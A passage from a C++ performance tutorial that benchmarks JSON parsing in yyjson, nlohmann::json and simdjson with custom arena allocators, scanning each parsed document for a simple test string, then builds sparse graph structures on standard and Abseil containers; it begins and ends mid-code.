    constexpr int bits_count = end_bit_ - start_bit_ + 1;
    std::uint64_t val = reinterpret_cast<std::uint64_t>(ptr);
    std::uint64_t extracted_tag = (val >> start_bit_) & ((1ULL << bits_count) - 1ULL);
    std::uint64_t const clear_mask = ~(((1ULL << bits_count) - 1ULL) << start_bit_);
    val &= clear_mask;
    return {reinterpret_cast<void *>(val), static_cast<std::uint16_t>(extracted_tag)};
}

yyjson_alc yyjson_wrap_arena_tag(arena_t &arena) noexcept {
    yyjson_alc alc;
    alc.ctx = &arena;

    //? There is a neat trick that allows us to use a lambda as a
    //? C-style function pointer by using the unary `+` operator.
    //? Assuming our buffer is only 4 KB, a 16-bit unsigned integer is enough...
    using alc_size_t = std::uint16_t;
    alc.malloc = +[](void *ctx, size_t size_native) noexcept -> void * {
        alc_size_t size = static_cast<alc_size_t>(size_native);
        std::byte *result = allocate_from_arena(*static_cast<arena_t *>(ctx), size);
        if (!result) return nullptr;
        return pointer_tag(result, size);
    };

    alc.realloc = +[](void *ctx, void *ptr, size_t old_size_native, size_t size_native) noexcept -> void * {
        alc_size_t size = static_cast<alc_size_t>(size_native);
        auto [real_ptr, old_size_from_ptr] = pointer_untag(ptr);
        assert(old_size_native == old_size_from_ptr);
        std::byte *new_ptr = reallocate_from_arena(                           //
            *static_cast<arena_t *>(ctx), static_cast<std::byte *>(real_ptr), //
            old_size_from_ptr, size_native);
        if (!new_ptr) return nullptr;
        return pointer_tag(new_ptr, size);
    };

    alc.free = +[](void *ctx, void *ptr) noexcept -> void {
        auto [real_ptr, size] = pointer_untag(ptr);
        deallocate_from_arena(*static_cast<arena_t *>(ctx), static_cast<std::byte *>(real_ptr), size);
    };
    return alc;
}

yyjson_alc yyjson_wrap_malloc(arena_t &) noexcept {
    yyjson_alc alc;
    alc.ctx = NULL;
    alc.malloc = +[](void *, size_t size) noexcept -> void * { return malloc(size); };
    alc.realloc = +[](void *, void *ptr, size_t, size_t size) noexcept -> void * { return realloc(ptr, size); };
    alc.free = +[](void *, void *ptr) noexcept -> void { free(ptr); };
    return alc;
}

typedef yyjson_alc (*yyjson_alc_wrapper)(arena_t &);

static void json_yyjson(bm::State &state, yyjson_alc_wrapper alc_wrapper = yyjson_wrap_malloc) {

    if (alc_wrapper == &yyjson_wrap_arena_tag)
        if (!enable_pointer_tagging()) state.SkipWithError("Pointer tagging not supported");

    // Wrap our custom arena into a `yyjson_alc` structure, alternatively we could use:
    //
    //    char yyjson_buffer[4096];
    //    yyjson_alc_pool_init(&alc, yyjson_buffer, sizeof(yyjson_buffer));
    //
    using arena_t = arena_t;
    arena_t arena;

    // Repeat the checks many times
    std::size_t bytes_processed = 0;
    std::size_t peak_usage = 0;
    std::size_t count_calls = 0;
    std::size_t max_alloc = 0;
    std::size_t iteration = 0;
    for (auto _ : state) {

        std::string_view packet_json = packets_json[iteration++ % 3];
        bytes_processed += packet_json.size();

        yyjson_read_err error;
        std::memset(&error, 0, sizeof(error));

        yyjson_alc alc = alc_wrapper(arena);
        yyjson_doc *doc = yyjson_read_opts(                 //
            (char *)packet_json.data(), packet_json.size(), //
            YYJSON_READ_NOFLAG, &alc, &error);
        if (!error.code) bm::DoNotOptimize(contains_xss_in_yyjson(yyjson_doc_get_root(doc)));
        peak_usage = std::max(peak_usage, arena.total_allocated);
        count_calls = std::max(count_calls, arena.unique_allocs);
        max_alloc = std::max(max_alloc, arena.max_alloc_size);
        yyjson_doc_free(doc);
    }
    state.SetBytesProcessed(bytes_processed);

    if (peak_usage) {
        state.counters["peak_usage"] = bm::Counter(peak_usage, bm::Counter::kAvgThreads);
        state.counters["mean_alloc"] = bm::Counter(peak_usage * 1.0 / count_calls, bm::Counter::kAvgThreads);
        state.counters["max_alloc"] = bm::Counter(max_alloc, bm::Counter::kAvgThreads);
    }
}

BENCHMARK_CAPTURE(json_yyjson, malloc, yyjson_wrap_malloc)->MinTime(10)->Name("json_yyjson<malloc>");
BENCHMARK_CAPTURE(json_yyjson, malloc, yyjson_wrap_malloc)
    ->MinTime(10)
    ->Name("json_yyjson<malloc>")
    ->Threads(physical_cores());

BENCHMARK_CAPTURE(json_yyjson, prepend, yyjson_wrap_arena_prepend)->MinTime(10)->Name("json_yyjson<arena, prepend>");
BENCHMARK_CAPTURE(json_yyjson, prepend, yyjson_wrap_arena_prepend)
    ->MinTime(10)
    ->Name("json_yyjson<arena, prepend>")
    ->Threads(physical_cores());

#if defined(__x86_64__) || defined(__i386__) // On Arm checking for support is much more complex
#if !defined(__LA57__)                       // On x86-64, the Linux kernel can disable the 5-level paging
BENCHMARK_CAPTURE(json_yyjson, tag, yyjson_wrap_arena_tag)->MinTime(10)->Name("json_yyjson<arena, tag>");
BENCHMARK_CAPTURE(json_yyjson, tag, yyjson_wrap_arena_tag)
    ->MinTime(10)
    ->Name("json_yyjson<arena, tag>")
    ->Threads(physical_cores());
#endif // !defined(__LA57__)
#endif // defined(__x86_64__) || defined(__i386__)

/**
 *  The `nlohmann::json` library is designed to be simple and easy to use, but it's
 *  not the most efficient or flexible. This should be clear even from the interface
 *  level. Let's design a small `std::allocator` alternative, similar to STL's
 *  polymorphic allocator, but with a fixed buffer arena and avoiding all of the
 *  `virtual` nonsense :)
 */
#define JSON_NO_IO 1
#include <nlohmann/json.hpp>
template <template <typename> typename allocator_>

struct json_containers_for_alloc {
    // Must allow `map<Key, Value, typename... Args>`, replaces `std::map`
    template <typename key_type_, typename value_type_, typename...>
    using object = std::map<key_type_, value_type_, std::less<>, allocator_<std::pair<key_type_ const, value_type_>>>;

    // Must allow `vector<Value, typename... Args>`, replaces `std::vector`
    template <typename value_type_, typename...>
    using array = std::vector<value_type_, allocator_<value_type_>>;

    using string = std::basic_string<char, std::char_traits<char>, allocator_<char>>;
};

template <template <typename> typename allocator_>
using json_with_alloc = nlohmann::basic_json<               //
    json_containers_for_alloc<allocator_>::template object, // JSON object
    json_containers_for_alloc<allocator_>::template array,  // JSON array
    typename json_containers_for_alloc<allocator_>::string, // string type
    bool,                                                   // boolean type
    std::int64_t,                                           // integer type
    std::uint64_t,                                          // unsigned type
    double,                                                 // float type
    allocator_,                                             // must allow `allocator<Value>`, replaces `std::allocator`
    nlohmann::adl_serializer,                               // must allow `serializer<Value>`
    std::vector<std::uint8_t, allocator_<std::uint8_t>>,    // binary type
    void                                                    // custom base class
    >;

/**
 *  The `allocate_from_arena` and `deallocate_from_arena` are fairly elegant and simple.
 *  But we have no way of supplying our `arena_t` instance to the `nlohmann::json`
 *  library and it has no mechanism internally to propagate the allocator state to the nested
 *  containers:
 *
 *      switch (t) {
 *          case value_t::object: {
 *              AllocatorType<object_t> alloc;
 *              std::allocator_traits<decltype(alloc)>::destroy(alloc, object);
 *              std::allocator_traits<decltype(alloc)>::deallocate(alloc, object, 1);
 *              break;
 *          }
 *          case value_t::array: {
 *              ...
 *
 *  So with `nlohmann::json` we are forced to use some singleton @b `thread_local` state,
 *  which is an immediate @b code-smell, while with `yyjson` we can pass a context object down!
 */

thread_local arena_t thread_local_arena;

template <typename value_type_>
struct arena_allocator {
    using value_type = value_type_;

    arena_allocator() noexcept = default;

    template <typename other_type_>
    arena_allocator(arena_allocator<other_type_> const &) noexcept {}

    value_type *allocate(std::size_t n) noexcept(false) {
        if (auto ptr = allocate_from_arena(thread_local_arena, n * sizeof(value_type)); ptr)
            return reinterpret_cast<value_type *>(ptr);
        else
            throw std::bad_alloc();
    }

    void deallocate(value_type *ptr, std::size_t n) noexcept {
        deallocate_from_arena(thread_local_arena, reinterpret_cast<std::byte *>(ptr), n * sizeof(value_type));
    }

    // Rebind mechanism and comparators are for compatibility with STL containers
    template <typename other_type_>
    struct rebind {
        using other = arena_allocator<other_type_>;
    };
    bool operator==(arena_allocator const &) const noexcept { return true; }
    bool operator!=(arena_allocator const &) const noexcept { return false; }
};

template <typename json_type_>
bool contains_xss_nlohmann(json_type_ const &j) noexcept {
    if (j.is_object()) {
        for (auto const &it : j.items())
            if (contains_xss_nlohmann(it.value())) return true;
        return false;
    }
    else if (j.is_array()) {
        for (auto const &elem : j)
            if (contains_xss_nlohmann(elem)) return true;
        return false;
    }
    else if (j.is_string()) {
        using string_t = typename json_type_::string_t;
        auto const &s = j.template get_ref<string_t const &>();
        return s.find("<script>alert('XSS')</script>") != string_t::npos;
    }
    else { return false; }
}

using default_json = json_with_alloc<std::allocator>;
using arena_json = json_with_alloc<arena_allocator>;

enum class exception_handling_t { throw_k, noexcept_k };

template <typename json_type_, exception_handling_t exception_handling_>
static void json_nlohmann(bm::State &state) {
    std::size_t bytes_processed = 0;
    std::size_t peak_usage = 0;
    std::size_t count_calls = 0;
    std::size_t max_alloc = 0;
    std::size_t iteration = 0;
    for (auto _ : state) {

        std::string_view packet_json = packets_json[iteration++ % 3];
        bytes_processed += packet_json.size();

        json_type_ json;
        // The vanilla default (recommended) behavior is to throw exceptions on parsing errors.
        // As we know from the error handling benchmarks, exceptions can be extremely slow,
        // if they are thrown frequently.
        if constexpr (exception_handling_ == exception_handling_t::throw_k) {
            try {
                json = json_type_::parse(packet_json);
                bm::DoNotOptimize(contains_xss_nlohmann(json));
            }
            catch (typename json_type_::exception const &e) {
                continue;
            }
        }
        // There is, however, a much nicer way to do it avoiding exceptions.
        // https://json.nlohmann.me/features/parsing/parse_exceptions/#switch-off-exceptions
        //
        else {
            json = json_type_::parse(packet_json, nullptr, false);
            if (!json.is_discarded()) bm::DoNotOptimize(contains_xss_nlohmann(json));
        }
        if constexpr (!std::is_same_v<json_type_, default_json>) {
            peak_usage = std::max(peak_usage, thread_local_arena.total_allocated);
            count_calls = std::max(count_calls, thread_local_arena.unique_allocs);
            max_alloc = std::max(max_alloc, thread_local_arena.max_alloc_size);
        }
    }
    state.SetBytesProcessed(bytes_processed);

    if (peak_usage) {
        state.counters["peak_usage"] = bm::Counter(peak_usage, bm::Counter::kAvgThreads);
        state.counters["mean_alloc"] = bm::Counter(peak_usage * 1.0 / count_calls, bm::Counter::kAvgThreads);
        state.counters["max_alloc"] = bm::Counter(max_alloc, bm::Counter::kAvgThreads);
    }
}

BENCHMARK(json_nlohmann<default_json, exception_handling_t::throw_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<std::allocator, throw>");
BENCHMARK(json_nlohmann<arena_json, exception_handling_t::throw_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<arena_allocator, throw>");
BENCHMARK(json_nlohmann<default_json, exception_handling_t::noexcept_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<std::allocator, noexcept>");
BENCHMARK(json_nlohmann<arena_json, exception_handling_t::noexcept_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<arena_allocator, noexcept>");
BENCHMARK(json_nlohmann<default_json, exception_handling_t::throw_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<std::allocator, throw>")
    ->Threads(physical_cores());
BENCHMARK(json_nlohmann<arena_json, exception_handling_t::throw_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<arena_allocator, throw>")
    ->Threads(physical_cores());
BENCHMARK(json_nlohmann<default_json, exception_handling_t::noexcept_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<std::allocator, noexcept>")
    ->Threads(physical_cores());
BENCHMARK(json_nlohmann<arena_json, exception_handling_t::noexcept_k>)
    ->MinTime(10)
    ->Name("json_nlohmann<arena_allocator, noexcept>")
    ->Threads(physical_cores());

/**
 *  simdjson is designed for high-performance JSON parsing using SIMD instructions.
 *  It provides On-Demand parsing which is particularly efficient for selective data extraction.
 */
#include <simdjson.h>

bool contains_xss_in_simdjson_ondemand(simdjson::ondemand::value element) noexcept {

    // Handle objects
    if (element.type() == simdjson::ondemand::json_type::object) {
        simdjson::ondemand::object obj;
        if (element.get_object().get(obj) == simdjson::SUCCESS) {
            for (auto sub : obj) {
                simdjson::ondemand::value val;
                if (sub.value().get(val) == simdjson::SUCCESS)
                    if (contains_xss_in_simdjson_ondemand(val)) return true;
            }
        }
        return false;
    }
    // Handle arrays
    else if (element.type() == simdjson::ondemand::json_type::array) {
        simdjson::ondemand::array arr;
        if (element.get_array().get(arr) == simdjson::SUCCESS) {
            for (auto sub : arr) {
                simdjson::ondemand::value val;
                if (sub.get(val) == simdjson::SUCCESS)
                    if (contains_xss_in_simdjson_ondemand(val)) return true;
            }
        }
        return false;
    }
    // Handle strings
    else if (element.type() == simdjson::ondemand::json_type::string) {
        std::string_view str;
        if (element.get_string().get(str) == simdjson::SUCCESS)
            return str.find("<script>alert('XSS')</script>") != std::string_view::npos;
    }
    return false;
}

bool contains_xss_in_simdjson_dom(simdjson::dom::element element) noexcept {
    if (element.is_object()) {
        for (auto [key, val] : element.get_object())
            if (contains_xss_in_simdjson_dom(val)) return true;
    }
    else if (element.is_array()) {
        for (auto val : element.get_array())
            if (contains_xss_in_simdjson_dom(val)) return true;
    }
    else if (element.is_string()) {
        std::string_view str = element.get_string();
        return str.find("<script>alert('XSS')</script>") != std::string_view::npos;
    }
    return false;
}

static void json_simdjson_ondemand(bm::State &state) {
    std::size_t bytes_processed = 0;
    std::size_t iteration = 0;

    // Pre-allocate padded strings outside the hot path
    simdjson::padded_string padded_strings[3] = {
        simdjson::padded_string(packets_json[0]),
        simdjson::padded_string(packets_json[1]),
        simdjson::padded_string(packets_json[2]),
    };

    // On-demand parser reuses internal buffers
    simdjson::ondemand::parser parser;
    simdjson::ondemand::document doc;

    for (auto _ : state) {
        std::size_t const packet_index = iteration++ % 3;
        bytes_processed += packets_json[packet_index].size();

        auto error = parser.iterate(padded_strings[packet_index]).get(doc);
        if (error == simdjson::SUCCESS) {
            simdjson::ondemand::value root;
            if (doc.get_value().get(root) == simdjson::SUCCESS)
                bm::DoNotOptimize(contains_xss_in_simdjson_ondemand(root));
        }
    }

    state.SetBytesProcessed(bytes_processed);
}

static void json_simdjson_dom(bm::State &state) {
    std::size_t bytes_processed = 0;
    std::size_t iteration = 0;

    // Pre-allocate padded strings outside the hot path
    simdjson::padded_string padded_strings[3] = {
        simdjson::padded_string(packets_json[0]),
        simdjson::padded_string(packets_json[1]),
        simdjson::padded_string(packets_json[2]),
    };

    // Reuse the state
    simdjson::dom::parser parser;
    simdjson::dom::element doc;

    for (auto _ : state) {
        std::size_t const packet_index = iteration++ % 3;
        bytes_processed += packets_json[packet_index].size();

        auto error = parser.parse(padded_strings[packet_index]).get(doc);
        if (error == simdjson::SUCCESS) bm::DoNotOptimize(contains_xss_in_simdjson_dom(doc));
    }

    state.SetBytesProcessed(bytes_processed);
}

BENCHMARK(json_simdjson_ondemand)->MinTime(10)->Name("json_simdjson<ondemand>");
BENCHMARK(json_simdjson_dom)->MinTime(10)->Name("json_simdjson<dom>");
BENCHMARK(json_simdjson_ondemand)->MinTime(10)->Name("json_simdjson<ondemand>")->Threads(physical_cores());
BENCHMARK(json_simdjson_dom)->MinTime(10)->Name("json_simdjson<dom>")->Threads(physical_cores());

/**
 *  The results for the single-threaded case and the multi-threaded case without
 *  Simultaneous Multi-Threading @b (SMT), with 16 threads on 16 Intel Xeon 4
 *  cores, are as follows:
 *
 *  - `json_yyjson<malloc>`:                       @b 358 ns       @b 763 ns
 *  - `json_yyjson<arena>`:                        @b 319 ns       @b 642 ns
 *  - `json_nlohmann<std::allocator, throw>`:      @b 5'933 ns     @b 11'412 ns
 *  - `json_nlohmann<arena_allocator, throw>`:     @b 5'266 ns     @b 10'240 ns
 *  - `json_nlohmann<std::allocator, noexcept>`:   @b 4'251 ns     @b 8'132 ns
 *  - `json_nlohmann<arena_allocator, noexcept>`:  @b 3'711 ns     @b 7'076 ns
 *
 *  The reason, why `yyjson` numbers are less affected by the allocator change,
 *  is because it doesn't need many dynamic allocations. It manages a linked list
 *  of arena's just like the static one we've allocated on stack:
 *
 *      #define YYJSON_ALC_DYN_MIN_SIZE 0x1000 // 4 KB
 *
 *  Some of Unum's libraries, like `usearch` can take multiple allocators for
 *  different parts of a complex hybrid data-structure with clearly divisible
 *  memory management patterns. A.k.a. part of the structure is append-only,
 *  and another part is frequently modified, but only in fixed-size blocks,
 *  perfect for an "arena" allocator.
 *
 *  If you are ambitious enough to build advanced memory allocators, check
 *  out the implementation of `jemalloc`, `mimalloc`, `tcmalloc`, and `hoard`.
 *
 *  @see Heap Layers project by Emery Berger: https://github.com/emeryberger/Heap-Layers
 *
 *  If you want to learn more about data-serialization, read about Google's Protocol
 *  Buffers often called @b protobuf, as well as Cloudflare's Cap'n Proto, and MsgPack.
 *  Just remember, the most common solution is definitely not the best one in this case ;)
 *
 *  @see ProtoBuf's issues discussion on HackerNews: https://news.ycombinator.com/item?id=26931581
 */

#pragma endregion // JSON, Allocators, and Designing Complex Containers

#pragma region Trees, Graphs, and Data Layouts
/**
 *  We already understand the cost of accessing non-contiguous memory, cache misses,
 *  pointer chasing, split loads, data locality, and even parallelism, and asynchrony,
 *  but it's not the same as concurrency and concurrent data-structures.
 *
 *  Let's imagine a somewhat realistic app, analyzing a @b sparse_weighted_undirected_graph
 *  structure, with a Page-Rank-like algorithm:
 *
 *  1. Typical weighted directed graph structure, built on nested @b `std::unordered_map`s.
 *  2. Cleaner, single-level @b `std::map` with transparent comparison function.
 *  3. Flat design on top of a @b `absl::flat_hash_set` of tuples, taking the best of 2 and 3.
 *
 *  In code, a simplified implementation may look like:
 *
 *  1. @b `std::unordered_map <std::uint16_t, std::unordered_map<std::uint16_t, float>>`
 *  2. @b `std::map <std::pair<std::uint16_t, std::uint16_t>, float, ...>`
 *  3. @b `absl::flat_hash_set <std::tuple<std::uint16_t, std::uint16_t, float>, ...>`
 *
 *  Moreover, this is the perfect place to explore, how a memory allocator can be
 *  passed down to the data-structure, and how it can be used to optimize the memory
 *  management of the graph.
 *
 *  We will define the following APIs:
 *
 *  - `upsert_edge(from, to, weight)`: Inserts or updates an existing edge between two vertices.
 *  - `get_edge(from, to)`: Retrieves the `std::optional` weight of the edge between two vertices.
 *  - `remove_edge(from, to)`: Removes the edge between two vertices, if present.
 *  - `for_edges(from, visitor)`: Applies a callback to all edges starting from a vertex.
 *  - `size()`: Returns the number of vertices and edges in the graph.
 *  - `reserve(capacity)`: Reserves memory for the given number of vertices.
 *  - `compact()`: Compacts the memory layout of the graph, preparing for read-intensive workloads.
 *
 *  None of the interfaces raise exceptions directly, but will propagate the exceptions
 *  of the underlying associative container for now.
 *
 *  @see "Designing a Fast, Efficient, Cache-friendly Hash Table, Step by Step"
 *       by Matt Kulukundis at CppCon 2017: https://youtu.be/ncHmEUmJZf4
 */
#include <map> // `std::map`

using vertex_id_t = std::uint16_t; // 65'536 vertex IDs should be enough for everyone :)
using edge_weight_t = float;       // Weights are typically floating-point numbers

struct graph_size_t {
    std::size_t vertices = 0;
    std::size_t edges = 0;
};

/**
 *  The most common way to define a sparse graph in C++ applications is to use
 *  a two-level nested associative container (like `std::unordered_map` or `std::map`).
 *
 *     struct basic_graph_unordered_maps {
 *         std::unordered_map<vertex_id_t, std::unordered_map<vertex_id_t, edge_weight_t>> vertices_;
 *     };
 *
 *  That's not great, assuming the memory allocations happen independently for each
 *  vertex, and the memory layout is not contiguous. Let's generalize it to arbitrary
 *  memory allocators and propagate the parent allocator state to the child containers.
 *
 *  Assuming the `unordered_map` will store the state of the allocator internally, we
 *  don't need to add a separate member field in the `basic_graph_unordered_maps` structure...
 *  But if we were to add one - there is a @b `[[no_unique_address]]` attribute in C++20,
 *  which can be used in such cases to save space!
 *
 *  @see No-Unique-Address attribute: https://en.cppreference.com/w/cpp/language/attributes/no_unique_address
 */
template <typename allocator_type_ = std::allocator<std::byte>>
struct basic_graph_unordered_maps {

    using allocator_type = allocator_type_;
    using equal_t = std::equal_to<vertex_id_t>; // Equality check for vertex IDs
    using hash_t = std::hash<vertex_id_t>;      // Hash function for vertex IDs

    using inner_allocator_type = typename std::allocator_traits<allocator_type_>::template rebind_alloc<
        std::pair<vertex_id_t const, edge_weight_t>>;
    using inner_map_type = std::unordered_map<vertex_id_t, edge_weight_t, hash_t, equal_t, inner_allocator_type>;
    using outer_allocator_type = typename std::allocator_traits<allocator_type_>::template rebind_alloc<
        std::pair<vertex_id_t const, inner_map_type>>;
    using outer_map_type = std::unordered_map<vertex_id_t, inner_map_type, hash_t, equal_t, outer_allocator_type>;

    outer_map_type vertices_;

    explicit basic_graph_unordered_maps(allocator_type const &alloc = allocator_type()) noexcept(false)
        : vertices_(0, hash_t {}, equal_t {}, alloc) {}

    void reserve(graph_size_t capacity) noexcept(false) { vertices_.reserve(capacity.vertices); }

    graph_size_t size() const noexcept {
        graph_size_t size;
        size.vertices = vertices_.size();
        for (auto const &[_, inner] : vertices_) size.edges += inner.size();
        return size;
    }

    void upsert_edge(vertex_id_t from, vertex_id_t to, edge_weight_t weight) noexcept(false) {
        if (from == to) return; // Skip self-loop

        // Now inserting a new edge should be trivial, right? Maybe something like this:
        //
        //      vertices_[from][to] = weight, vertices_[to][from] = weight;
        //
        // That, however, hides the inner map allocation logic, and we can't propagate
        // the allocator state down to the inner map. So we have to do it manually:
        auto it = vertices_.find(from);
        if (it == vertices_.end())
            it = vertices_
                     .emplace( //
                         std::piecewise_construct, std::forward_as_tuple(from),
                         std::forward_as_tuple(         //
                             1,                         // At least one bucket for the new entry
                             vertices_.hash_function(), // The parent's hash function
                             vertices_.key_eq(),        // The parent's equality check
                             vertices_.get_allocator()  // The parent's run-time allocator:
                             ))
                     .first;
        it->second[to] = weight;

        // Repeat in the opposite direction:
        it = vertices_.find(to);
        if (it == vertices_.end())
            it = vertices_
                     .emplace( //
                         std::piecewise_construct, std::forward_as_tuple(to),
                         std::forward_as_tuple(         //
                             1,                         // At least one bucket for the new entry
                             vertices_.hash_function(), // The parent's hash function
                             vertices_.key_eq(),        // The parent's equality check
                             vertices_.get_allocator()  // The parent's run-time allocator:
                             ))
                     .first;
        it->second[from] = weight;
    }

    std::optional<edge_weight_t> get_edge(vertex_id_t from, vertex_id_t to) const noexcept {
        if (auto it = vertices_.find(from); it != vertices_.end())
            if (auto jt = it->second.find(to); jt != it->second.end()) return jt->second;
        return std::nullopt;
    }

    void remove_edge(vertex_id_t from, vertex_id_t to) noexcept {
        // It's unlikely that we are removing a non-existent edge
        if (auto it = vertices_.find(from); it != vertices_.end()) [[likely]]
            it->second.erase(to);
        if (auto it = vertices_.find(to); it != vertices_.end()) [[likely]]
            it->second.erase(from);
    }

    void compact() noexcept(false) {
        // The `std::unordered_map::rehash(0)` may be used to force an unconditional rehash,
        // such as after suspension of automatic rehashing by temporarily increasing `max_load_factor()`.
        vertices_.rehash(0);
        for (auto &[_, inner] : vertices_) inner.rehash(0);
    }

    template <typename visitor_type_>
    void for_edges(vertex_id_t from, visitor_type_ visitor) const noexcept {
        if (auto it = vertices_.find(from); it != vertices_.end())
            for (auto const &[to, weight] : it->second) visitor(from, to, weight);
    }
};

/**
 *  Assuming the graph is sparse, the size of the inner containers will differ greatly.
 *  We can balance the situation by flattening our 2-level construction into a single
 *  associative container, with a custom @b `less_t` comparison function.
 *
 *      struct basic_graph_map {
 *          struct less_t {
 *              using is_transparent = std::true_type;
 *              bool operator()(vertex_ids_t const &, vertex_ids_t const &) const noexcept { ... }
 *              bool operator()(vertex_id_t, vertex_ids_t const &) const noexcept { ... }
 *              bool operator()(vertex_ids_t const &, vertex_id_t) const noexcept { ... }
 *          }
 *          std::map<vertex_ids_t, edge_weight_t, less_t> edges_;
 *      };
 *
 *  The comparison function object must define @b `is_transparent` and support not only
 *  a comparison between two keys (`vertex_ids_t` in this case), but also between a key
 *  and an arbitrary "search key" that will be used for lookups (like `vertex_id_t`).
 *
 *  Assuming `std::map` is a strictly ordered Binary Search Tree @b (BST), usually
 *  a Red-Black Tree, we can order it in the lexigraphical order of the `(from, to)` pairs,
 *  and use @b `std::map::equal_range` to iterate over all edges starting from a given vertex.
 *
 *  ? Even though our data-structure contains "edges" as opposed to "vertices + their edges",
 *  ? the fact that all edges are flattened and ordered by the source vertex ID, allows us
 *  ? to reuse this structure in both "vertex-centric" and "edge-centric" algorithms.
 *
 *  We can use C++20 three-way comparison operator @b `<=>` to define the comparison
 *  functions just once per "other type", and the default `std::less` will automatically
 *  work. Comparing with another `vertex_ids_t` is straightforward, and will result in a
 *  @b `std::strong_ordering`, while comparing with a `vertex_id_t` will result in a less
 *  strict @b `std::weak_ordering`.
 */
#include <compare>       // `std::weak_ordering`
#include <tuple>         // `std::tie`
#include <unordered_map> // `std::unordered_map`

struct vertex_ids_t {
    vertex_id_t from, to;

    std::strong_ordering operator<=>(vertex_ids_t other) const noexcept {
        return std::tie(from, to) <=> std::tie(other.from, other.to);
    }
    std::weak_ordering operator<=>(vertex_id_t other) const noexcept { return from <=> other; }
};

template <typename allocator_type_ = std::allocator<std::byte>>
struct basic_graph_map {

    using allocator_type = allocator_type_;
    using compare_t = std::less<>;
    using map_allocator_type = typename std::allocator_traits<allocator_type_>::template rebind_alloc<
        std::pair<vertex_ids_t const, edge_weight_t>>;
    using map_type = std::map<vertex_ids_t, edge_weight_t, compare_t, map_allocator_type>;

    map_type edges_;

    void reserve([[maybe_unused]] graph_size_t) noexcept {
        //! The `std::map` doesn't support `reserve` 🤕
    }

    graph_size_t size() const noexcept {
        if (edges_.empty()) return {};
        graph_size_t size;
        // The number of edges is half the container size, as we store each edge twice.
        size.edges = edges_.size() / 2;
        // Assuming all the edges are ordered by their source vertex ID,
        // we can iterate through tuples and check, how many unique vertices we have.
        size.vertices = 1;
        auto it = edges_.begin();
        auto last_id = it->first.from;
        while (++it != edges_.end())
            if (it->first.from != last_id) ++size.vertices, last_id = it->first.from;
        return size;
    }

    void upsert_edge(vertex_id_t from, vertex_id_t to, edge_weight_t weight) noexcept(false) {
        if (from == to) return; // Skip self-loop
        edges_.emplace(vertex_ids_t(from, to), weight);
        edges_.emplace(vertex_ids_t(to, from), weight);
    }

    std::optional<edge_weight_t> get_edge(vertex_id_t from, vertex_id_t to) const noexcept {
        if (auto it = edges_.find(vertex_ids_t(from, to)); it != edges_.end()) return it->second;
        return std::nullopt;
    }

    void remove_edge(vertex_id_t from, vertex_id_t to) noexcept {
        edges_.erase(vertex_ids_t(from, to));
        edges_.erase(vertex_ids_t(to, from));
    }

    void compact() noexcept {
        // The `std::map` is already a balanced BST, so no need to do anything here.
    }

    template <typename visitor_type_>
    void for_edges(vertex_id_t from, visitor_type_ visitor) const noexcept {
        auto [begin, end] = edges_.equal_range(from);
        for (auto it = begin; it != end; ++it) visitor(from, it->first.to, it->second);
    }
};

/**
 *  During construction, we need fast lookups and insertions - so a single-level hash-map
 *  would be the best choice. But during processing, we need to iterate over all edges
 *  starting from a given vertex, and with non-flat hash-map and a typical hash function,
 *  the iteration would be slow.
 *
 *  Instead, we can override the hash function to only look at source vertex ID, but use
 *  both identifiers for equality comparison. Assuming that hash function is highly
 *  unbalanced for a sparse graph, we need to pre-allocate more memory.
 *
 *  ! Sadly, the `absl::flat_hash_set` doesn't yet support the three-way comparison operator,
 *  ! so we are manually defining the `equal_t` for every possible pair of arguments.
 */

#include <absl/container/flat_hash_set.h> // `absl::flat_hash_set`
#include <absl/hash/hash.h>               // `absl::Hash`

struct edge_t {
    vertex_id_t from;
    vertex_id_t to;
    edge_weight_t weight;

    //! NVCC's `std::construct_at` requires those default constructors
    constexpr edge_t() noexcept = default;
    constexpr edge_t(edge_t const &) noexcept = default;
    constexpr edge_t(vertex_id_t from, vertex_id_t to, edge_weight_t weight) noexcept
        : from(from), to(to), weight(weight) {}
};

static_assert( //
    sizeof(edge_t) == sizeof(vertex_id_t) + sizeof(vertex_id_t) + sizeof(edge_weight_t),
    "With a single-level flat structure we can guarantee structure packing");

template <typename allocator_type_ = std::allocator<std::byte>>
struct basic_graph_flat_set {

    struct equal_t {
        using is_transparent = std::true_type;
        bool operator()(edge_t const &lhs, edge_t const &rhs) const noexcept {
            return lhs.from == rhs.from && lhs.to == rhs.to;
        }
        bool operator()(vertex_id_t lhs, edge_t const &rhs) const noexcept { return lhs == rhs.from; }
        bool operator()(edge_t const &lhs, vertex_id_t rhs) const noexcept { return lhs.from == rhs; }
        bool operator()(edge_t const &lhs, vertex_ids_t const &rhs) const noexcept {
            return lhs.from == rhs.from && lhs.to == rhs.to;
        }
        bool operator()(vertex_ids_t const &lhs, edge_t const &rhs) const noexcept {
            return lhs.from == rhs.from && lhs.to == rhs.to;
        }
    };

    struct hash_t {
        using is_transparent = std::true_type;
        std::size_t operator()(vertex_id_t from) const noexcept { return absl::Hash<vertex_id_t> {}(from); }
        std::size_t operator()(edge_t const &edge) const noexcept { return absl::Hash<vertex_id_t> {}(edge.from); }
        std::size_t operator()(vertex_ids_t const &pair) const noexcept {
            return absl::Hash<vertex_id_t> {}(pair.from);
        }
    };

    using allocator_type = allocator_type_;
    using set_allocator_type = typename std::allocator_traits<allocator_type>::template rebind_alloc<allocator_type>;
    using flat_set_type = absl::flat_hash_set<edge_t, hash_t, equal_t, set_allocator_type>;

    flat_set_type edges_;

    explicit basic_graph_flat_set(allocator_type const &alloc = allocator_type()) noexcept(false)
        : edges_(0 /* bucket_count */, hash_t {}, equal_t {}, alloc) {}

    void reserve(graph_size_t capacity) noexcept(false) {
        // Assuming the irregular structure of our graph, it's a great idea to "over-provision"
        // memory by changing the `max_load_factor` to a lower value, like 0.5, to reduce the
        // number of unsuccessful probes.
        //
        // That operation, however, is a no-op in Abseil and is only provided for compatibility
        // with the STL, so we resort to a much more blunt approach - reserving a large number
        // of slots 🤦‍♂️
        edges_.reserve(capacity.edges * 2);
    }

    graph_size_t size() const noexcept {
        graph_size_t size;
        size.edges = edges_.size();
        size.vertices = 0;
        for (auto const &edge : edges_) size.vertices = std::max(size.vertices, edge.from);
        return size;
    }

    void upsert_edge(vertex_id_t from, vertex_id_t to, edge_weight_t weight) noexcept(false) {
